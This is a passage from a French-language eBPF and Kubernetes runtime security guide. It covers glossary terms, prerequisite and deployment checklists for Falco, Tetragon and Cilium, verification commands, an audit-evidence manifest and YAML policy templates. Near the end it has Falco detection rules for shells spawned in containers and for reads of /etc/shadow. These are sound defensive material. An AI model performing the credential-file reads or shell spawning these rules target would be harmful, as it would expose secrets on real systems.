| **SVID** | *SPIFFE Verifiable Identity Document* : document d'identité signé pour un workload (souvent un certificat X.509 ou JWT) délivré par SPIFFE/SPIRE. | Un SVID identifie un workload pour mTLS/autorisation ; il ne remplace pas la politique réseau ni la détection runtime, et sa rotation/confiance doit être gérée. |
| **SPIFFE / SPIRE** | Standard d'identité de workload (SPIFFE) et implémentation de référence (SPIRE) pour délivrer et faire tourner des SVID. | Identité cryptographique ≠ identité réseau : un pod compromis peut utiliser son SVID légitime ; corrélez avec le comportement runtime. |
| **Audit Kubernetes** | Journal des appels API (utilisateur, verbe, ressource, code, source IP), configurable par politique d'audit. | Volume élevé et risque de secrets dans les objets ; sans politique d'audit couvrant `exec`, `secrets` et changements de specs, les angles morts persistent. |
| **Événement Kubernetes** | Objet `Event` décrivant un changement d'état (démarrage, échec, éviction, etc.), avec une rétention courte. | Ne contient pas nécessairement les actions applicatives ou les appels API sensibles ; ce n'est pas un journal d'audit complet. |

## A.7 Détection, preuve, incident et exploitation

| Terme | Définition précise | Piège ou confusion |
|---|---|---|
| **MITRE ATT&CK** | Base de tactiques et techniques adverses, incluant une matrice pour les conteneurs. | Une technique n'est pas une règle ni une preuve : plusieurs signaux ou aucun peuvent la couvrir. Utilisez-la pour cartographier la couverture et les angles morts, pas pour cocher une conformité. |
| **TTP** | *Tactics, Techniques and Procedures* : mode opératoire d'un attaquant (objectif, technique, procédure concrète). | Les TTP sont plus stables que les outils, mais évoluent aussi ; une détection uniquement fondée sur un nom de binaire est fragile. |
| **IoC** | *Indicator of Compromise* : artefact observable (hash, IP, domaine, nom de fichier). | Se périme vite dès que l'attaquant recycle son outil ; un blocage IoC ne détecte pas un binaire renommé ni un nouveau domaine. |
| **IoA** | *Indicator of Attack* : comportement suspect (lecture de jeton, exec inhabituel, sortie anormalement volumineuse). | Plus robuste face au changement d'outil mais génère plus de faux positifs ; exige une ligne de base et des exceptions étroites. |
| **Triage** | Qualification rapide : vrai/faux positif, gravité, périmètre, priorité et action. | « Alerte reçue » n'est pas « incident confirmé » ; inversement, une alerte unique peut cacher une chaîne. Documentez la décision et les incertitudes. |
| **Chaîne de preuve** | Ensemble d'artefacts horodatés UTC, sourcés, hashés, à accès restreint et à provenance traçable, du prélèvement à la restitution. | Un journal copié sans source, sans heure UTC ni hash est contestable ; une capture d'écran n'est pas une preuve complète. |
| **Preuve d'audit** | Artefact démontrant qu'un contrôle a fonctionné sur un périmètre et une période (configuration, règle, test, alerte, hash, accès). | Une preuve sans période, sans propriétaire ni test de restauration reste une affirmation ; la conformité ne se déduit pas de la présence d'un outil. |
| **Confinement** | Ensemble d'actions graduées isolant un workload sans nécessairement le détruire : quarantaine réseau, révocation d'identité, neutralisation ciblée, coupure du workload/nœud. | Supprimer le pod détruit la preuve et peut déclencher une recréation ; un confinement trop large coupe des flux légitimes. |
| **Kill switch** | Arrêt d'urgence testé et réversible (quarantaine, `Sigkill` ciblé, coupure de namespace) avec portée, autorisation et journal de décision. | Non testé, ce n'est qu'une intention ; non limité, il peut couper un moteur de trading ; mal documenté, il ne résiste pas à un audit. |
| **Runbook** | Procédure versionnée : déclencheur, rôles, étapes, critères de sortie, rollback et communication. | Un runbook non rejoué en exercice se révèle inutilisable à 3 h du matin ; il doit citer les commandes et les preuves attendues. |
| **Chronologie UTC** | Suite d'événements horodatés en temps universel coordonné, avec source, acteur, action, niveau de confiance et preuve. | Mélanger heures locales, logs applicatifs et alertes sans normalisation casse la corrélation ; un écart d'horloge doit être mesuré, corrigé et signalé. |
| **NTP / chrony** | Protocoles de synchronisation d'horloges ; condition d'une corrélation fiable entre nœuds et sources. | Une dérive de quelques secondes suffit à casser une fenêtre de corrélation serrée ; surveillez l'écart et forcez UTC dans les exports. |
| **Corrélation** | Rapprochement de signaux de sources différentes par clés stables et fenêtre temporelle pour produire une alerte de plus haute confiance. | Corréler uniquement par timestamp, IP ou nom de pod est fragile ; deux capteurs qui voient la même action ne font pas deux faits indépendants. |
| **Déduplication** | Fusion d'événements ou d'alertes représentant le même fait, en conservant les sources comme preuves. | Dédupliquer ne signifie pas supprimer les événements bruts ; conservez la trace de chaque source et une clé de déduplication stable. |
| **Normalisation** | Mise au format commun (UTC, tenant, cluster, namespace, pod UID, conteneur, source, sévérité, règle, référence brute) avant corrélation et stockage. | Un schéma non testé à chaque montée de version produit des champs vides ou des faux rapprochements. |
| **Multi-tenant** | Partage de la plateforme entre plusieurs équipes, entités ou stratégies avec isolation des identités, réseaux, données et accès. | Un namespace seul n'est pas une frontière de sécurité complète ; les nœuds, agents et buffers restent partagés. |
| **Plan de contrôle sécurité** | Ensemble versionné des politiques, règles, configurations, exceptions et tests qui pilote les capteurs. | Un `kubectl apply` manuel hors dépôt crée une dérive non auditée ; un correctif d'urgence doit être journalisé puis régularisé. |
| **GitOps** | Le dépôt Git est la source de vérité ; un contrôleur réconcilie l'état du cluster avec les commits approuvés. | Un `sync` automatique sans tests ni approbation peut propager une erreur à tous les tenants ; `selfHeal` peut masquer une modification malveillante. |
| **Policy as code** | Politiques Cilium, `TracingPolicy`, règles Falco, RBAC et admission exprimées comme du code testé et revu. | Une politique syntaxiquement valide peut être fonctionnellement dangereuse (sélecteur trop large) ; les tests négatifs sont indispensables. |
| **SIEM** | *Security Information and Event Management* : centralisation, corrélation, détection, cas et rétention des événements de sécurité. | Le SIEM n'est pas une sauvegarde ; sans plan de restauration, une corruption efface la preuve. Une alerte sans propriétaire n'existe pas. |
| **Lac de données (data lake)** | Stockage central d'événements bruts ou normalisés pour l'investigation et le rejeu. | Le coût d'ingestion et de requête peut exploser sans filtrage, classes de rétention et accès par tenant. |
| **OpenTelemetry (OTel)** | Standard et SDK/collecteur pour collecter, transformer et exporter métriques, traces et logs. | Les logs runtime ne sont pas des traces applicatives ; un collecteur qui échoue peut accumuler une file locale et donner l'illusion que les données sont dans le SIEM. |
| **Rétention** | Durée de conservation par classe de données, avec stockage chaud/froid et accès associés. | Une rétention illimitée coûte cher ; une rétention trop courte peut détruire une preuve avant l'audit ou l'investigation. Décidez par classe de données et obligations. |
| **SLO / SLI / budget d'erreur** | SLI : mesure ; SLO : objectif sur une fenêtre ; budget d'erreur : marge acceptable avant action. | Un SLO sans source de mesure, fenêtre, propriétaire ni action en cas de dépassement n'est pas un SLO. Un SLO de disponibilité ne remplace pas un SLO de perte d'événements. |
| **RPO / RTO** | RPO : perte de données maximale admissible ; RTO : durée maximale de reprise après sinistre. | Un RPO de 5 minutes exige une réplication testée, pas seulement une sauvegarde nocturne ; un RTO non chronométré n'est pas une preuve. |
| **WORM / stockage immuable** | Stockage en écriture unique et lecture multiple (ou versionné) protégeant les preuves contre la modification ou la suppression. | Un stockage immuable mal sauvegardé ou mal restauré reste une hypothèse ; testez la restauration et vérifiez les hashes. |
| **Surcoût eBPF** | CPU et latence ajoutés par le hook, le programme, le filtrage, le transport et le traitement utilisateur. | Dépend d'abord de la fréquence du hook et du chemin ; une moyenne faible peut cacher une queue p99 dégradée. Mesurez avant/après sur une charge représentative. |
| **Jitter** | Variation de la latence autour d'une médiane. | Quelques centaines de microsecondes sont négligeables pour un batch mais importantes pour un moteur de trading ; regardez la distribution, pas seulement la moyenne. |
| **Canari** | Sous-ensemble (nœud, namespace, pod) recevant d'abord une version ou une politique. | Sans critères de sortie, métriques et rollback testé, ce n'est qu'un déploiement lent. |
| **Chemin critique** | Ensemble des opérations entre un événement de marché et l'émission d'un ordre. | Un agent de sécurité qui partage ce cœur ou y ajoute une variance peut coûter plus cher que l'incident évité ; isolez les cœurs et mesurez p99. |
| **Pinning / housekeeping / NUMA** | Affinité CPU (`taskset`, cpuset), cœurs réservés au système/IRQ/agents, et placement mémoire par nœud NUMA. | Un cœur logique « libre » peut partager un cœur physique via l'hyperthreading ; déplacer un agent sans déplacer ses IRQ ou son cpuset cgroup est souvent insuffisant. |

## A.8 Index alphabétique

`ATT&CK` (A.7), `BCC` (A.2), `BPF token` (A.1), `bpftool` (A.1), `bpftrace` (A.2), `BTF` (A.1), `canari` (A.7), `CAP_*` (A.1), `cardinalité` (A.2), `cgroup` (A.1, A.6), `Cilium` (A.5), `CiliumNetworkPolicy` (A.5), `Cluster Mesh` (A.5), `CO-RE` (A.1), `comm` (A.1), `confinement` (A.7), `corrélation` (A.7), `CRI / crictl` (A.6), `déduplication` (A.7), `drops` (A.1, A.3), `eBPF` (A.1), `exec_id` (A.4), `Falco` (A.3), `Falcosidekick` (A.3), `Falco Talon` (A.3), `fentry/fexit` (A.2), `GitOps` (A.7), `helper` (A.1), `Hook` (A.2), `Hubble` (A.5), `identité` (A.5), `IoA` / `IoC` (A.7), `JIT` (A.1), `kprobe` / `kretprobe` (A.2), `kill switch` (A.7), `kmod` (A.3), `L7 / FQDN` (A.5), `libbpf` (A.1), `LSM` (A.1), `map` (A.1), `MITRE ATT&CK` (A.7), `modern_ebpf` (A.3), `mTLS` (A.5), `multi-tenant` (A.7), `namespace` (A.6), `NetworkPolicy` (A.5), `NTP` (A.7), `OCI` (A.6), `OpenTelemetry` (A.7), `Override` (A.4), `perf buffer` (A.1), `PID / TID / TGID` (A.1), `Post` (A.4), `preuve d'audit` (A.7), `RBAC` (A.6), `ring buffer` (A.1), `RPO / RTO` (A.7), `runbook` (A.7), `sampling` (A.2), `seccomp` (A.6), `sélecteur Tetragon` (A.4), `ServiceAccount` (A.6), `SIEM` (A.7), `Sigkill` (A.4), `Signal` (A.4), `SLO` (A.7), `SPIFFE / SVID` (A.6), `surcoût` (A.7), `tail call` (A.1), `TC / TCX` (A.2), `Tetragon` (A.4), `TracingPolicy` (A.4), `TracingPolicyNamespaced` (A.4), `tracepoint` (A.2), `TTP` (A.7), `unprivileged_bpf_disabled` (A.1), `uprobe / uretprobe` (A.2), `verifier` (A.1), `vmlinux.h` (A.1), `XDP` (A.2).

# Annexe B — Checklists et modèles

Cette annexe fournit des listes de contrôle opérationnelles et des modèles YAML prêts à adapter. Elle complète les modules 1 à 9 : **Falco alerte sans bloquer par défaut**, **Tetragon peut enforcement dans le noyau**, **Cilium porte le CNI et les politiques réseau**. Les noms de champs, de ports, de métriques et d'options varient selon les versions : vérifiez-les dans votre environnement et documentez la version utilisée.

> **Avertissement**
> Tous les modèles sont destinés à un laboratoire ou à une revue préalable. Ne déployez jamais une politique d'enforcement, une politique réseau en allow-list ou une règle de blocage sans test positif, test négatif, test de non-régression, mesure de coût et plan de retour arrière. Les noms d'objets et les chemins doivent être adaptés à votre périmètre.

## B.1 Checklist de prérequis eBPF

À valider avant tout TP ou déploiement de capteur eBPF.

### Hôte et noyau

- [ ] Noyau et architecture notés (`uname -r`, `uname -m`) ; version minimale vérifiée pour chaque outil (BPF LSM, ring buffer, `modern_ebpf`, `fentry`).
- [ ] BTF disponible et lisible : `test -r /sys/kernel/btf/vmlinux` ; taille cohérente (`ls -lh`).
- [ ] Options noyau utiles connues : `CONFIG_DEBUG_INFO_BTF`, `CONFIG_BPF_SYSCALL`, `CONFIG_BPF_JIT`, `CONFIG_BPF_EVENTS`, `CONFIG_BPF_LSM` si LSM, `CONFIG_NET_CLS_BPF`/`CONFIG_NET_ACT_BPF` si tc, `CONFIG_BPF_KPROBE_OVERRIDE` si `Override` sur kprobe.
- [ ] `lsm=` et `/sys/kernel/security/lsm` vérifiés pour BPF LSM ; ne pas supposer que `CONFIG_BPF_LSM` suffit.
- [ ] `unprivileged_bpf_disabled` lu : `2` attendu sur un hôte durci ; tout `0` est documenté et accepté par une revue sécurité.
- [ ] `bpffs` monté si épinglage : `mount | grep bpf`, sinon `mount -t bpf bpf /sys/fs/bpf` dans le lab.
- [ ] Groupe `bpf`/`perf` ou capacités adaptées disponibles ; limitation `memlock` vérifiée sur les noyaux anciens (`ulimit -l`).
- [ ] Espace disque, RAM et nombre de vCPU suffisants pour le cluster de lab (kind, Falco, Tetragon, Cilium).

### Outils et versions

- [ ] `bpftool version`, `bpftrace --version`, `kubectl version`, `helm version`, `kind --version`, `jq --version` notés.
- [ ] CLI `cilium`, `hubble`, `tetra` disponibles ou chemins d'installation documentés ; versions alignées sur les composants du cluster.
- [ ] Distribution et paquets connus (`bpftool`, `bpftrace`, `bcc-tools`, `linux-tools-$(uname -r)`, en-têtes noyau si `kmod`).
- [ ] Driver Falco cible choisi (`modern_ebpf`, `auto`, `kmod`) et compatibilité testée sur le noyau cible.
- [ ] Versions des charts Helm et des images épinglées ; notes de version lues pour les changements de CRD et de format d'événement.
- [ ] Runtime de conteneurs identifié (`containerd`, `cri-o`, `docker`) et endpoint CRI connu pour `crictl`.

### Privilèges et sécurité

- [ ] Un compte non privilégié ne peut pas charger de programme eBPF (`rôle` et `unprivileged_bpf_disabled` testés).
- [ ] Accès aux DaemonSets privilégiés (Falco, Tetragon, Cilium) restreint par RBAC ; aucun namespace applicatif ne peut modifier les politiques globales.
- [ ] Namespaces et étiquettes de tenant prêts ; `Pod Security` évalué (`restricted` pour les charges applicatives).
- [ ] Clés, jetons et secrets absents des dépôts, des valeurs Helm et des journaux de test.
- [ ] Périmètre de test jetable ou cluster kind dédié ; aucun test sur un poste partagé ou un serveur de production.
- [ ] Plan de nettoyage connu : arrêt des outils propres, suppression des politiques, des namespaces et des clusters.

### Commandes de vérification

```bash
uname -r
uname -m
test -r /sys/kernel/btf/vmlinux && ls -lh /sys/kernel/btf/vmlinux
cat /proc/sys/kernel/unprivileged_bpf_disabled
cat /sys/kernel/security/lsm 2>/dev/null || true
mount | grep -E 'bpf|tracefs' || true
command -v bpftool bpftrace kubectl helm kind jq cilium hubble tetra gcc
bpftool version
bpftrace --version
grep -E 'CONFIG_(DEBUG_INFO_BTF|BPF_LSM|BPF_KPROBE_OVERRIDE|BPF_JIT)' /boot/config-$(uname -r) 2>/dev/null || true
```

## B.2 Checklist de déploiement Falco

### Avant déploiement

- [ ] Driver choisi et testé : `modern_ebpf` recommandé sur noyau récent avec BTF ; `auto` en repli ; `kmod` seulement si nécessaire et documenté.
- [ ] Namespace, release Helm, version chart et image Falco épinglées.
- [ ] `falco.priority` défini consciemment (en lab `debug` pour tout charger ; en production, seuil choisi et documenté).
- [ ] Sortie choisie : stdout JSON ou gRPC/HTTP vers Falcosidekick/SIEM ; pas de stdout bloqué par un collecteur lent.
- [ ] Règles personnalisées relues : noms uniques, pas de doublon avec le ruleset par défaut, macros et listes définies.
- [ ] Exceptions relues : étroites, nommées, avec propriétaire, date de revue/expiration et test voisin.
- [ ] Collecteur Kubernetes (`k8s-metacollector`/plugin `k8smeta`) ou champs disponibles vérifiés ; champs manquants connus.
- [ ] Rétention et redaction des journaux décidées ; pas de jetons en clair dans les sorties.
- [ ] Ressources CPU/mémoire demandées et limites définies ; nœuds de trading éventuellement dédiés.

### Déploiement et vérification

- [ ] `helm install` ou `helm upgrade` avec `-f values.yaml` versionné ; `helm history` disponible pour rollback.
- [ ] DaemonSet en `Running` sur tous les nœuds attendus ; nombre de pods prêts = nombre de nœuds attendus.
- [ ] Journaux de démarrage : driver effectif, règles chargées, aucune erreur de syntaxe ou de chargement.
- [ ] Test positif : alerte attendue émise avec les bons champs (pod, conteneur, proc, fichier, priorité).
- [ ] Test négatif : cas légitime non alerte ou exception étroite efficacité prouvée.
- [ ] Test voisin : un processus proche non excepté déclenche toujours.
- [ ] Preuve de non-blocage : la commande détectée s'exécute et son code de retour est cohérent.
- [ ] Drops vérifiés dans les journaux/métriques ; cause documentée si non nul.
- [ ] Rollback testé (révision Helm précédente ou valeurs sans la règle).

### Commandes de vérification

```bash
kubectl -n falco rollout status ds/falco --timeout=180s
kubectl -n falco get pods -o wide
kubectl -n falco logs ds/falco -c falco --tail=100 | grep -iE 'driver|modern|loading rules|error|drop' || true
helm history falco -n falco
# Vérification des règles chargées (adapter le conteneur et le chemin à la chart)
kubectl -n falco exec ds/falco -c falco -- sh -c 'ls /etc/falco/rules.d/ 2>/dev/null || true'
# Métriques internes si le webserver Falco est activé (port et noms à vérifier)
FALCO_POD=$(kubectl -n falco get pod -l app.kubernetes.io/name=falco \
  -o jsonpath='{.items[0].metadata.name}')
kubectl -n falco port-forward pod/"$FALCO_POD" 8765:8765 >/dev/null 2>&1 &
PF_PID=$!
sleep 1
curl -s http://127.0.0.1:8765/metrics | grep -iE 'falco|event|drop' | head -30 || true
kill "$PF_PID" 2>/dev/null || true
```

## B.3 Checklist de déploiement Tetragon

### Avant déploiement

- [ ] Noyau ≥ 5.3 (5.15+ recommandé), BTF disponible, CRD Tetragon compatibles avec la version du chart.
- [ ] Version du chart et de l'image épinglées ; notes de version lues (CRD, actions, format d'événement).
- [ ] Politiques rédigées en `Post` d'abord ; aucune action `Sigkill`, `Signal` ou `Override` sans revue.
- [ ] Portée choisie : `TracingPolicyNamespaced` ou `TracingPolicy` avec `podSelector`/`matchWorkloads`/`matchNamespaces`.
- [ ] Sélecteurs étroits : chemin exact, argument typé correctement, index vérifié ; pas de sélecteur vide sur un hook chaud.
- [ ] Pods de test identifiés et jetables ; binaire de test dans un chemin unique (`/tmp/...`).
- [ ] RBAC restreint pour créer/modifier/supprimer les `TracingPolicy` ; accès à `kube-system` et aux DaemonSets protégé.
- [ ] Export des événements (`export-stdout`, gRPC, OTel) dimensionné ; rétention et redaction définies.
- [ ] Plan de rollback : suppression ou modification de la politique, retour en `Post`, preuve de test.

### Déploiement et vérification

- [ ] CRD présentes : `tracingpolicies.cilium.io`, `tracingpoliciesnamespaced.cilium.io`.
- [ ] DaemonSet `tetragon` prêt sur tous les nœuds ; conteneurs `tetragon` et `export-stdout` sains.
- [ ] Politique acceptée : `kubectl get tracingpolicy` / `kubectl get tracingpolicynamespaced -n <ns>` ; pas d'erreur de chargement dans les journaux de l'agent.
- [ ] Test positif : événement observé avec le bon pod, le bon processus, le bon argument et l'action attendue.
- [ ] Test négatif : un binaire ou un chemin voisin ne produit pas d'événement.
- [ ] Pour l'enforcement : code de sortie attendu (`137` pour `SIGKILL`, `143` pour `SIGTERM`), processus légitime intact, shell/pod toujours vivant.
- [ ] Rollback testé : suppression de la politique, exécution redevenue possible, preuve conservée.
- [ ] Drops `ringbuf` et volume d'événements surveillés ; agent non saturé.
- [ ] Coût mesuré sur les hooks chauds (`sys_execve`, `tcp_connect`, `security_file_permission`).

### Commandes de vérification

```bash
kubectl get crd | grep -i tracingpolicy
kubectl -n kube-system rollout status ds/tetragon --timeout=180s
kubectl -n kube-system get pods -l app.kubernetes.io/name=tetragon -o wide
kubectl -n kube-system logs ds/tetragon -c tetragon --tail=100
kubectl -n kube-system logs ds/tetragon -c export-stdout --tail=50
kubectl get tracingpolicy
kubectl get tracingpolicynamespaced -A
kubectl describe tracingpolicy <nom-politique>
```

## B.4 Checklist de déploiement Cilium et Hubble

### Avant déploiement

- [ ] Mode d'installation choisi : CNI principal ou complément ; si Cilium est CNI, le CNI par défaut est désactivé (`disableDefaultCNI`) et `kubeProxyReplacement` est décidé.
- [ ] Paramètres réseau validés : `podSubnet`, MTU, tunnel ou routage natif, chiffrement éventuel, `ipam.mode`.
- [ ] `k8sServiceHost` et `k8sServicePort` connus si `kubeProxyReplacement=true` ; adresse de l'API joignable depuis les pods.
- [ ] Versions chart/images épinglées ; compatibilité Kubernetes/Cilium/Hubble vérifiée ; CRD lues avant mise à jour.
- [ ] Hubble activé (relay, UI selon besoin) ; port-forward ou exposition maîtrisée ; accès à l'API Hubble restreint.
- [ ] Politiques existantes (Cilium et Kubernetes) inventoriées ; labels des pods et namespaces vérifiés.
- [ ] Règles DNS et sorties métier recensées avant toute allow-list ; plan de test positif/négatif.
- [ ] Chiffrement (WireGuard/IPsec) évalué : MTU, CPU, conformité, clés, test de latence.
- [ ] Rétention et export Hubble décidés ; pas de collecte de payloads sensibles par défaut.

### Déploiement et vérification

- [ ] `cilium status --wait` : Cilium, Operator et Hubble `OK` ; encryption affichée si activée.
- [ ] Tous les nœuds couverts ; `kubectl get ciliumendpoints -A` montre des endpoints prêts.
- [ ] Connectivité initiale prouvée avant toute politique (`curl` vers chaque service concerné).
- [ ] Politique appliquée : test autorisé réussi, test refusé échoue, verdict `DROPPED` visible dans Hubble.
- [ ] DNS interne autorisé, nom externe non autorisé refusé ; cache vidé ou nom jamais résolu utilisé pour le test négatif.
- [ ] L7 ciblé (si activé) : méthode et chemin autorisés/refusés, codes HTTP attendus ; TLS non terminé documenté comme angle mort.
- [ ] Portée vérifiée : politique limitée au namespace ou aux labels prévus ; pas de CCNP non revue.
- [ ] Rollback testé : suppression des politiques, retour au comportement antérieur, preuve conservée.
- [ ] Drops/pertes Hubble et saturation des agents surveillés.

### Commandes de vérification

```bash
cilium status --wait
cilium config view | grep -Ei 'kube-proxy|tunnel|encryption|hubble|identity'
kubectl get ciliumendpoints -A -o wide
kubectl get cnp -A
kubectl get ccnp 2>/dev/null || true
kubectl get networkpolicy -A
cilium hubble port-forward >/dev/null 2>&1 &
sleep 1
hubble status
hubble observe --namespace <ns> --last 20
hubble observe --namespace <ns> --verdict DROPPED --last 20
```

## B.5 Checklist de durcissement des sondes

- [ ] Choisir le hook le plus stable et le moins fréquent qui répond au besoin ; éviter les kprobes sur des fonctions très chaudes sans filtre.
- [ ] Filtrer au plus près de l'événement : cgroup, PID, chemin, argument, binaire, namespace, label ; ne pas compter sur `grep` aval.
- [ ] Préférer compteurs, histogrammes et maps per-CPU pour les événements fréquents ; remonter l'événement individuel seulement si nécessaire.
- [ ] Événements individuels : ring buffer dimensionné, consommateur rapide, sortie non bloquante, batch raisonnable ; pas de `printf` par événement en production.
- [ ] Surveiller les pertes (`drops`) et la santé de l'agent ; alerter sur toute perte des sources critiques.
- [ ] Éviter `bpf_trace_printk` en production ; éviter les chaînes et opérations coûteuses dans le noyau.
- [ ] Maps bornées (`max_entries`), préférer `LRU_HASH` pour les flux ; vérifier `bpftool map list` et la mémoire noyau.
- [ ] Aucune donnée sensible inutile dans les événements (jetons, mots de passe, arguments complets) ou redaction ciblée avant export.
- [ ] Politiques et règles versionnées, testées positivement, négativement et en non-régression.
- [ ] Portée minimale : namespace, sélecteur de pod, labels ; pas de politique cluster-wide sans revue et canari.
- [ ] Enforcement uniquement après observation, avec rollback testé et journal de décision.
- [ ] Respecter les capacités minimales ; ne jamais exposer un DaemonSet privilégié à un utilisateur non fiable.
- [ ] Coût mesuré sur charge représentative : CPU agent, latence p99, drops, volume SIEM ; documenter le budget.
- [ ] Compatibilité testée sur chaque noyau cible ; prévoir un test de chargement avant rollout.

```bash
# Inventaire en lecture seule
bpftool prog list
bpftool map list
bpftool link list
# Vérifier la présence de programmes des agents (lecture seule)
bpftool prog list | grep -iE 'falco|tetragon|cilium' || true
# Vérifier les maps les plus grosses (adapter le parsing à votre version)
bpftool map list | head -50
```

## B.6 Checklist de détection et de réponse

### Détection

- [ ] Les sources critiques sont déployées et prêtes sur tous les nœuds attendus (couverture vérifiée).
- [ ] Règles et politiques chargées sans erreur ; un test positif récent prouve que la chaîne alerte.
- [ ] Un test négatif récent prouve qu'un cas légitime ne déclenche pas ; exception étroite revue.
- [ ] Les pertes sont nulles sur les sources critiques ; toute perte est expliquée et suivie.
- [ ] Les horloges sont synchronisées (NTP/chrony) et les exports normalisés en UTC.
- [ ] Les alertes sont routées avec sévérité, propriétaire et canal ; une alerte critique atteint une astreinte.
- [ ] La déduplication et la corrélation sont testées : une même action vue par deux sources ne compte pas deux fois.
- [ ] Les journaux sont protégés : accès restreint, redaction des secrets, rétention définie.

### Réponse

- [ ] Triage : vrai/faux positif, gravité, périmètre, actifs et identités concernés ; décision consignée.
- [ ] Collecte avant destruction : processus, fichiers, journaux, specs, flux, audit, file locale OTel, hashes SHA-256, heure UTC.
- [ ] Confinement gradué : observation, quarantaine réseau, révocation d'identité, neutralisation ciblée, coupure du workload.
- [ ] Le confinement est limité (label/namespace/pod) et testé ; il ne supprime pas les preuves sans décision.
- [ ] Révocation des jetons/ServiceAccounts et rotation des secrets exposés ; vérification des accès API.
- [ ] Journal de décision : qui, quand (UTC), quoi, pourquoi, preuve, rollback.
- [ ] Communication : incident commander, SOC, plateforme, trading/risque, juridique/conformité selon classification.
- [ ] Post-mortem : chronologie UTC, causes, angles morts, actions correctives avec propriétaire et indicateur.
- [ ] Leçons intégrées : règle ou exception mise à jour, test ajouté, pipeline corrigé, runbook rejoué.

## B.7 Checklist de preuves d'audit

- [ ] Périmètre et période définis : clusters, nœuds, tenants, namespaces, contrôles.
- [ ] Inventaire des actifs et couverture des agents : nœuds prêts / nœuds attendus, écarts justifiés.
- [ ] Politiques et règles versionnées : commit, date, auteur, approbation, tests positif/négatif.
- [ ] Preuves de détection : alertes ou événements réels, règles déclenchées, taux de faux positifs, tests récents.
- [ ] Preuves réseau : politiques Cilium, tests positif/négatif, verdicts Hubble `DROPPED`.
- [ ] Preuves d'incident : cas, chronologie UTC, décisions, confinement, communication, post-mortem.
- [ ] Maîtrise des changements : PR approuvées, CI, historique GitOps/Helm, canari, rollback testé.
- [ ] Intégrité des journaux : hashes SHA-256, stockage immuable/versionné, accès restreint, test de restauration.
- [ ] SLO et pertes : disponibilité de collecte, perte d'événements critiques, latence de détection, files et drops.
- [ ] Gestion des accès : revue RBAC, MFA, comptes de service, accès break-glass journalisés.
- [ ] Exceptions : propriétaire, justification, étendue, date d'expiration, revue ; aucune exception permanente.
- [ ] Formation et exercices : participants, scénarios, résultats, actions correctives.

### Manifeste de preuve minimal

```yaml
evidence_id: EV-2026-001
incident_id: INC-2026-014
tenant: trading-a
period_utc: "2026-06-15T07:30:00Z/2026-06-15T10:00:00Z"
items:
  - id: falco-alerts
    source: falco
    path: evidence/falco-alerts.jsonl
    collected_at_utc: "2026-06-15T09:45:00Z"
    collected_by: soc-oncall
    sha256: "remplacer-par-le-hash-calcule"
    size_bytes: 0
    access: restricted-security
    retention: "politique-preuve-incident"
  - id: hubble-flows
    source: hubble
    path: evidence/hubble-flows.json
    collected_at_utc: "2026-06-15T09:46:00Z"
    collected_by: platform-oncall
    sha256: "remplacer-par-le-hash-calcule"
    size_bytes: 0
    access: restricted-security
    retention: "politique-preuve-incident"
```

```bash
mkdir -p evidence
date -u +%Y-%m-%dT%H:%M:%SZ > evidence/collecte_utc.txt
sha256sum evidence/* 2>/dev/null | grep -v 'SHA256SUMS' > evidence/SHA256SUMS || true
sha256sum -c evidence/SHA256SUMS
wc -c evidence/* >> evidence/collecte_utc.txt
```

## B.8 Modèles YAML

Les modèles ci-dessous sont volontairement minimaux et commentés. Remplacez les noms, namespaces, labels et chemins par ceux de votre laboratoire ; vérifiez les champs avec `kubectl apply --dry-run=server` et les tests positif/négatif.

### B.8.1 Tetragon — observer une exécution (`Post`)

```yaml
apiVersion: cilium.io/v1alpha1
kind: TracingPolicyNamespaced
metadata:
  name: lab-exec-observe
  namespace: lab-tetragon
spec:
  kprobes:
    - call: "sys_execve"
      syscall: true
      args:
        - index: 0
          type: "string"
      selectors:
        - matchArgs:
            - index: 0
              operator: "Equal"
              values: ["/tmp/lab-exec"]
          matchActions:
            - action: Post
```

Vérifications :

```bash
kubectl -n lab-tetragon get tracingpolicynamespaced
kubectl -n lab-tetragon describe tracingpolicynamespaced lab-exec-observe
kubectl -n kube-system logs ds/tetragon -c tetragon --tail=100 | grep -iE 'lab-exec-observe|error|fail' || true
kubectl exec -n lab-tetragon <pod> -- sh -c 'printf "#!/bin/sh\necho ok\n" > /tmp/lab-exec; chmod +x /tmp/lab-exec; /tmp/lab-exec'
```

### B.8.2 Tetragon — enforcement ciblé (`Sigkill`)

```yaml
apiVersion: cilium.io/v1alpha1
kind: TracingPolicyNamespaced
metadata:
  name: lab-exec-enforce
  namespace: lab-tetragon
spec:
  kprobes:
    - call: "sys_execve"
      syscall: true
      args:
        - index: 0
          type: "string"
      selectors:
        - matchArgs:
            - index: 0
              operator: "Equal"
              values: ["/tmp/lab-deny"]
          matchActions:
            - action: Sigkill
```

Vérifications :

```bash
kubectl exec -n lab-tetragon <pod> -- /tmp/lab-deny; echo "deny_exit=$?"
# Attendu : code 137 (128 + SIGKILL), aucun effet sur /tmp/lab-ok ni sur le shell
kubectl exec -n lab-tetragon <pod> -- /tmp/lab-ok; echo "ok_exit=$?"
kubectl -n lab-tetragon delete tracingpolicynamespaced lab-exec-enforce
kubectl exec -n lab-tetragon <pod> -- /tmp/lab-deny; echo "after_rollback_exit=$?"
```

### B.8.3 Tetragon — LSM avec `Override` (option avancée)

```yaml
apiVersion: cilium.io/v1alpha1
kind: TracingPolicy
metadata:
  name: lab-lsm-exec
spec:
  lsmhooks:
    - hook: "bprm_check_security"
      args:
        - index: 0
          type: "linux_binprm"
      selectors:
        - matchArgs:
            - index: 0
              operator: "Postfix"
              values: ["/tmp/lab-deny"]
          matchActions:
            - action: Override
              argError: -1
```

> **Piège**
> Ce modèle exige `CONFIG_BPF_LSM`, `lsm=...,bpf` et un nom de hook vérifié dans votre version. Sur kprobe, `Override` dépend de `CONFIG_BPF_KPROBE_OVERRIDE` et des fonctions injectables. Testez sur un pod jetable et prévoyez le rollback.

### B.8.4 Falco — règle, exception, macro et liste

```yaml
- list: lab_shell_binaries
  items: [bash, sh, dash, zsh, ksh]

- macro: lab_container_shell
  condition: >
    container and spawned_process
    and proc.name in (lab_shell_binaries)
    and proc.tty != 0

- rule: Lab Shell in Container
  desc: Shell interactif dans un conteneur de laboratoire
  condition: lab_container_shell
  output: >
    Shell in container (user=%user.name process=%proc.name
    cmdline=%proc.cmdline container=%container.name
    image=%container.image.repository)
  priority: NOTICE
  tags: [container, shell, mitre_execution]

- rule: Lab Read Sensitive File
  desc: Lecture de /etc/shadow dans un conteneur de laboratoire
  condition: >
    evt.type in (open, openat, openat2)
    and evt.is_open_read=true
    and fd.name=/etc/shadow
    and container
  output: >
    Sensitive file read (user=%user.name process=%proc.name
